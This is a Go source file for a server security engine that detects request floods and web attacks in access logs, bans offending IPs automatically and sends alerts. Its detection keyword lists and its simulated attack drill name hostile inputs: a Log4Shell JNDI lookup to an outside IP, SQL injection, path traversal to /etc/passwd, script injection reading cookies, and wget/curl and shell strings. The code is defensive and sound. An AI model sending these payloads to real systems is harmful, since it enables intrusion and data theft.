package security

import (
	"fmt"
	"math/rand"
	"net/url"
	"strings"
	"sync"
	"time"

	"trace-panel/internal/enricher"
	"trace-panel/internal/firewall"
	"trace-panel/internal/model"
	"trace-panel/internal/notify"
	"trace-panel/internal/storage"
)

type wafSignature struct {
	category string
	severity string
	label    string
	keywords []string
}

var wafSignatures = []wafSignature{
	{
		category: "rce",
		severity: "critical",
		label:    "远程命令/代码执行 (RCE)",
		keywords: []string{
			"${jndi:", "jndi:ldap", "jndi:rmi", "/bin/sh", "/bin/bash", "cmd.exe",
			"powershell", "php://input", "invokefunction", "call_user_func_array",
			"eval(base64_decode", "Runtime.getRuntime", "wget http", "curl http",
		},
	},
	{
		category: "sqli",
		severity: "high",
		label:    "SQL 注入攻击 (SQLi)",
		keywords: []string{
			"union select", "union all select", "information_schema", "benchmark(",
			"sleep(", "pg_sleep(", "waitfor delay", "extractvalue(", "updatexml(",
			"' or '1'='1", "\" or \"1\"=\"1", "' or 1=1", "concat(0x", "load_file(",
		},
	},
	{
		category: "xss",
		severity: "medium",
		label:    "跨站脚本攻击 (XSS)",
		keywords: []string{
			"<script", "javascript:", "onerror=", "onload=", "onmouseover=",
			"<svg/onload", "document.cookie", "<iframe", "alert(1)",
		},
	},
	{
		category: "lfi",
		severity: "high",
		label:    "目录穿越与文件包含 (LFI)",
		keywords: []string{
			"../", "..\\", "/etc/passwd", "/etc/shadow", "/proc/self/environ",
			"c:\\windows\\win.ini", "boot.ini",
		},
	},
	{
		category: "sensitive_probe",
		severity: "medium",
		label:    "敏感文件与后台探测",
		keywords: []string{
			"/.env", "/.git/config", "/wp-login.php", "/xmlrpc.php", "/phpmyadmin",
			"/pma/", "/adminer", "/actuator/env", "/vendor/phpunit", ".sql.gz",
			"/backup.zip", "/www.zip", "/config.php.bak",
		},
	},
}

var scannerUAs = []string{
	"sqlmap", "nuclei", "xray", "acunetix", "awvs", "nikto", "nessus",
	"masscan", "zgrab", "nmap", "dirbuster", "gobuster", "feroxbuster", "wpscan",
}

type ipRateSlot struct {
	windowID int64
	count    int
	wafHits  int
	wafWinID int64
}

// Engine coordinates real-time L7 CC detection, passive WAF scanning, L3/L4 DDoS telemetry,
// SSH brute-force monitoring, SSL cert checks, auto-mitigation, and Webhook notifications.
type Engine struct {
	store   *storage.Engine
	fw      *firewall.Manager
	locator *enricher.IPLocator
	webhook *notify.Dispatcher

	rateMu   sync.Mutex
	ipRates  map[string]*ipRateSlot
	err5xxTs int64
	err5xxCt int

	netMu      sync.RWMutex
	latestNet  model.NetworkTelemetry
	netHistory []model.NetHistoryPoint

	sslMu    sync.RWMutex
	sslCache []model.SSLCertStatus

	stopCh chan struct{}
}

func NewEngine(store *storage.Engine, fw *firewall.Manager, locator *enricher.IPLocator, webhook *notify.Dispatcher) *Engine {
	eng := &Engine{
		store:   store,
		fw:      fw,
		locator: locator,
		webhook: webhook,
		ipRates: make(map[string]*ipRateSlot),
		stopCh:  make(chan struct{}),
	}
	go eng.networkAndSSHLoop()
	go eng.sslInspectionLoop()
	return eng
}

func (e *Engine) Stop() {
	close(e.stopCh)
}

// InspectEntry analyzes every incoming access log entry in real time without blocking log ingestion.
func (e *Engine) InspectEntry(ent *model.LogEntry) {
	if ent == nil || ent.RemoteIP == "" || ent.Country == "本地网络" {
		return
	}
	settings := e.store.GetSettings()
	sec := settings.Security
	now := time.Now().Unix()

	// CRITICAL SAFETY: Never trigger real-time CC rate-limit or firewall auto-ban on historical/replayed log lines!
	isLiveTraffic := ent.Timestamp > 0 && (now-ent.Timestamp) <= 30 && (ent.Timestamp-now) <= 30
	if !isLiveTraffic {
		return
	}

	// 1. Track 5xx spike alerting
	if ent.Status >= 500 {
		e.rateMu.Lock()
		minSlot := now / 60
		if e.err5xxTs != minSlot {
			e.err5xxTs = minSlot
			e.err5xxCt = 0
		}
		e.err5xxCt++
		spike := e.err5xxCt == 25
		e.rateMu.Unlock()
		if spike && settings.Webhook.On5xxSpike {
			e.webhook.NotifyIfAllowed(
				settings.Webhook,
				"5xx_spike_"+ent.SiteID,
				"网站 5xx 服务端异常激增告警",
				fmt.Sprintf("- **站点**: %s\n- **最近 1 分钟 5xx 次数**: >= 25 次\n- **最近触发接口**: `%s`\n- **状态码**: `%d`",
					ent.Host, ent.URI, ent.Status),
			)
		}
	}

	// 2. Sliding-window L7 CC Flood & WAF counter
	winSec := int64(sec.CCWindowSec)
	if winSec <= 0 {
		winSec = 10
	}
	winID := now / winSec
	wafWinID := now / 300 // 5-minute WAF accumulation window

	e.rateMu.Lock()
	if len(e.ipRates) > 100000 {
		e.ipRates = make(map[string]*ipRateSlot)
	}
	slot := e.ipRates[ent.RemoteIP]
	if slot == nil {
		slot = &ipRateSlot{windowID: winID, wafWinID: wafWinID}
		e.ipRates[ent.RemoteIP] = slot
	}
	if slot.windowID != winID {
		slot.windowID = winID
		slot.count = 0
	}
	if slot.wafWinID != wafWinID {
		slot.wafWinID = wafWinID
		slot.wafHits = 0
	}
	// Count non-spider dynamic/page hits toward CC threshold
	if ent.SpiderName == "" {
		slot.count++
	}
	curCCCount := slot.count
	e.rateMu.Unlock()

	if sec.EnableCCDetect && sec.CCThresholdReqs > 0 && curCCCount == sec.CCThresholdReqs {
		autoBanned := false
		if sec.AutoMitigate {
			if _, err := e.fw.BlockIP(
				ent.RemoteIP,
				fmt.Sprintf("自动防御: CC 洪泛 (%ds 内达 %d 请求)", winSec, curCCCount),
				ent.SiteID,
				"",
				sec.AutoBanDurationSec,
			); err == nil {
				autoBanned = true
			}
		}
		qps := float64(curCCCount) / float64(winSec)
		ev := model.SecurityEvent{
			Timestamp:      ent.Timestamp,
			NodeID:         ent.NodeID,
			SiteID:         ent.SiteID,
			SiteName:       ent.Host,
			Category:       "cc_flood",
			Severity:       "critical",
			AttackLabel:    "CC 应用层高频洪泛",
			SourceIP:       ent.RemoteIP,
			Country:        ent.Country,
			Province:       ent.Province,
			City:           ent.City,
			ISP:            ent.ISP,
			Method:         ent.Method,
			TargetURI:      ent.URI,
			PayloadSnippet: fmt.Sprintf("%ds 内突发 %d 次请求 (约 %.1f QPS)", winSec, curCCCount, qps),
			AutoBanned:     autoBanned,
			HitCount:       int64(curCCCount),
		}
		_ = e.store.RecordSecurityEvent(ev)

		if settings.Webhook.OnCCAttack {
			e.webhook.NotifyIfAllowed(
				settings.Webhook,
				"cc_"+ent.RemoteIP,
				"检测到 CC 高频洪泛攻击",
				fmt.Sprintf("- **受攻站点**: %s\n- **攻击源 IP**: `%s` (%s %s %s)\n- **攻击速率**: %ds 内 %d 次 (%.1f QPS)\n- **目标接口**: `%s`\n- **自动处置**: %s",
					ent.Host, ent.RemoteIP, ent.Country, ent.Province, ent.ISP, winSec, curCCCount, qps, ent.URI,
					boolLabel(autoBanned, "已由内核防火墙自动封禁", "仅告警记录")),
			)
		}
	}

	// 3. Passive WAF Vulnerability & Malicious Scanner Inspection
	if !sec.EnableWAFDetect {
		return
	}

	cat, sev, label, matched := detectWAFThreat(ent)
	if cat == "" {
		return
	}

	e.rateMu.Lock()
	slot = e.ipRates[ent.RemoteIP]
	var wafHits int
	if slot != nil {
		slot.wafHits++
		wafHits = slot.wafHits
	}
	e.rateMu.Unlock()

	autoBanned := false
	if sec.AutoMitigate && sec.WAFAutoBanHits > 0 && wafHits >= sec.WAFAutoBanHits && (sev == "critical" || sev == "high") {
		if _, err := e.fw.BlockIP(
			ent.RemoteIP,
			fmt.Sprintf("自动防御: %s 累计触发 %d 次", label, wafHits),
			ent.SiteID,
			"",
			sec.AutoBanDurationSec,
		); err == nil {
			autoBanned = true
		}
	}

	_ = e.store.RecordSecurityEvent(model.SecurityEvent{
		Timestamp:      ent.Timestamp,
		NodeID:         ent.NodeID,
		SiteID:         ent.SiteID,
		SiteName:       ent.Host,
		Category:       cat,
		Severity:       sev,
		AttackLabel:    label,
		SourceIP:       ent.RemoteIP,
		Country:        ent.Country,
		Province:       ent.Province,
		City:           ent.City,
		ISP:            ent.ISP,
		Method:         ent.Method,
		TargetURI:      ent.URI,
		PayloadSnippet: matched,
		AutoBanned:     autoBanned,
		HitCount:       1,
	})

	if (sev == "critical" || autoBanned) && settings.Webhook.OnWebVuln {
		e.webhook.NotifyIfAllowed(
			settings.Webhook,
			"waf_"+cat+"_"+ent.RemoteIP,
			"高危 Web 漏洞利用攻击拦截告警",
			fmt.Sprintf("- **攻击类型**: %s\n- **目标站点**: %s\n- **攻击源 IP**: `%s` (%s %s)\n- **请求路径**: `%s %s`\n- **命中特征**: `%s`\n- **自动处置**: %s",
				label, ent.Host, ent.RemoteIP, ent.Country, ent.Province, ent.Method, ent.URI, matched,
				boolLabel(autoBanned, "已由内核防火墙自动拉黑", "已审计记录")),
		)
	}
}

func detectWAFThreat(ent *model.LogEntry) (category, severity, label, snippet string) {
	uaLower := strings.ToLower(ent.UserAgent)
	for _, sc := range scannerUAs {
		if strings.Contains(uaLower, sc) {
			return "scanner", "high", "恶意漏洞扫描器探测", "UA: " + truncateStr(ent.UserAgent, 120)
		}
	}

	// Decode URL percent-encoding once for accurate signature matching
	decodedURI, err := url.QueryUnescape(ent.URI)
	if err != nil {
		decodedURI = ent.URI
	}
	combined := strings.ToLower(decodedURI + " " + ent.Referer + " " + ent.PostBody)

	for _, sig := range wafSignatures {
		for _, kw := range sig.keywords {
			if strings.Contains(combined, strings.ToLower(kw)) {
				sample := decodedURI
				if ent.PostBody != "" && strings.Contains(strings.ToLower(ent.PostBody), strings.ToLower(kw)) {
					sample = "POST Body: " + ent.PostBody
				}
				return sig.category, sig.severity, sig.label, fmt.Sprintf("[%s] %s", kw, truncateStr(sample, 160))
			}
		}
	}
	return "", "", "", ""
}

// SimulateAttackDrill seeds realistic global & provincial multi-vector attacks (CC, SQLi, RCE, LFI, Scanner, SSH Brute)
// so users can immediately preview the animated World + China flyline attack maps and threat response console.
func (e *Engine) SimulateAttackDrill() int {
	now := time.Now().Unix()
	drillVectors := []struct {
		ip       string
		cat      string
		sev      string
		label    string
		method   string
		uri      string
		snippet  string
		hits     int64
		banned   bool
	}{
		{"185.220.101.42", "cc_flood", "critical", "CC 应用层高频洪泛", "POST", "/api/v2/checkout/pay", "10s 内突发 680 次请求 (68.0 QPS)", 680, true},
		{"45.155.205.91", "rce", "critical", "远程命令/代码执行 (RCE)", "POST", "/api/v2/gateway", "[${jndi:ldap://45.155.205.91:1389/Exploit}]", 18, true},
		{"104.21.56.88", "sqli", "high", "SQL 注入攻击 (SQLi)", "GET", "/products/detail?id=-1%20UNION%20SELECT%201,user(),version()", "[union select] /products/detail?id=-1 UNION SELECT 1,user(),version()", 42, false},
		{"113.68.91.204", "cc_flood", "critical", "CC 应用层高频洪泛", "GET", "/search?q=cloud", "10s 内突发 410 次请求 (41.0 QPS)", 410, true},
		{"180.97.88.35", "sqli", "high", "SQL 注入攻击 (SQLi)", "POST", "/api/v1/login", "[' or 1=1] POST Body: {\"username\":\"admin' OR 1=1--\"}", 27, false},
		{"115.193.112.64", "lfi", "high", "目录穿越与文件包含 (LFI)", "GET", "/download?file=../../../../etc/passwd", "[/etc/passwd] /download?file=../../../../etc/passwd", 19, true},
		{"171.210.55.120", "xss", "medium", "跨站脚本攻击 (XSS)", "GET", "/comment?msg=%3Cscript%3Ealert(document.cookie)%3C/script%3E", "[<script] /comment?msg=<script>alert(document.cookie)</script>", 14, false},
		{"58.49.102.77", "scanner", "high", "恶意漏洞扫描器探测", "GET", "/.env", "UA: Mozilla/5.0 (compatible; Nuclei - Open-source project)", 95, true},
		{"27.193.81.44", "ssh_brute", "high", "SSH 暴力破解攻击", "SSH", "sshd://port:22", "连续猜解 root / ubuntu 账号密码失败 26 次", 26, true},
		{"101.82.140.19", "sensitive_probe", "medium", "敏感文件与后台探测", "GET", "/.git/config", "[/.git/config] /.git/config", 33, false},
		{"114.242.66.15", "sensitive_probe", "medium", "敏感文件与后台探测", "GET", "/phpmyadmin/index.php", "[/phpmyadmin] /phpmyadmin/index.php", 21, false},
		{"157.55.39.201", "rce", "critical", "远程命令/代码执行 (RCE)", "POST", "/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php", "[php://input] eval-stdin.php", 12, true},
	}

	rng := rand.New(rand.NewSource(now))
	sites, _ := e.store.ListSites()
	siteID := "site_demo_portal"
	siteName := "www.trace-cloud.cn"
	if len(sites) > 0 {
		siteID = sites[0].ID
		siteName = sites[0].Name
	}

	// Override diverse global countries for international vectors so both World Map and China Map look rich & realistic
	intlOverrides := map[string]enricher.GeoResult{
		"185.220.101.42": {Country: "德国", Province: "Frankfurt", City: "Frankfurt", ISP: "Hetzhner"},
		"45.155.205.91":  {Country: "俄罗斯", Province: "Moscow", City: "Moscow", ISP: "Selectel"},
		"104.21.56.88":   {Country: "美国", Province: "California", City: "San Jose", ISP: "Cloudflare"},
		"157.55.39.201":  {Country: "新加坡", Province: "Singapore", City: "Singapore", ISP: "DigitalOcean"},
	}

	for _, v := range drillVectors {
		geo := e.locator.Lookup(v.ip)
		if ov, ok := intlOverrides[v.ip]; ok {
			geo = ov
		}
		targetSite := siteID
		if v.cat == "ssh_brute" {
			targetSite = "host"
		}
		_ = e.store.RecordSecurityEvent(model.SecurityEvent{
			Timestamp:      now - int64(rng.Intn(1800)),
			NodeID:         "local",
			SiteID:         targetSite,
			SiteName:       siteName,
			Category:       v.cat,
			Severity:       v.sev,
			AttackLabel:    v.label,
			SourceIP:       v.ip,
			Country:        geo.Country,
			Province:       geo.Province,
			City:           geo.City,
			ISP:            geo.ISP,
			Method:         v.method,
			TargetURI:      v.uri,
			PayloadSnippet: v.snippet,
			AutoBanned:     v.banned,
			HitCount:       v.hits,
		})
	}
	return len(drillVectors)
}

func truncateStr(s string, maxLen int) string {
	if len(s) <= maxLen {
		return s
	}
	return s[:maxLen] + "..."
}

func boolLabel(cond bool, t, f string) string {
	if cond {
		return t
	}
	return f
}
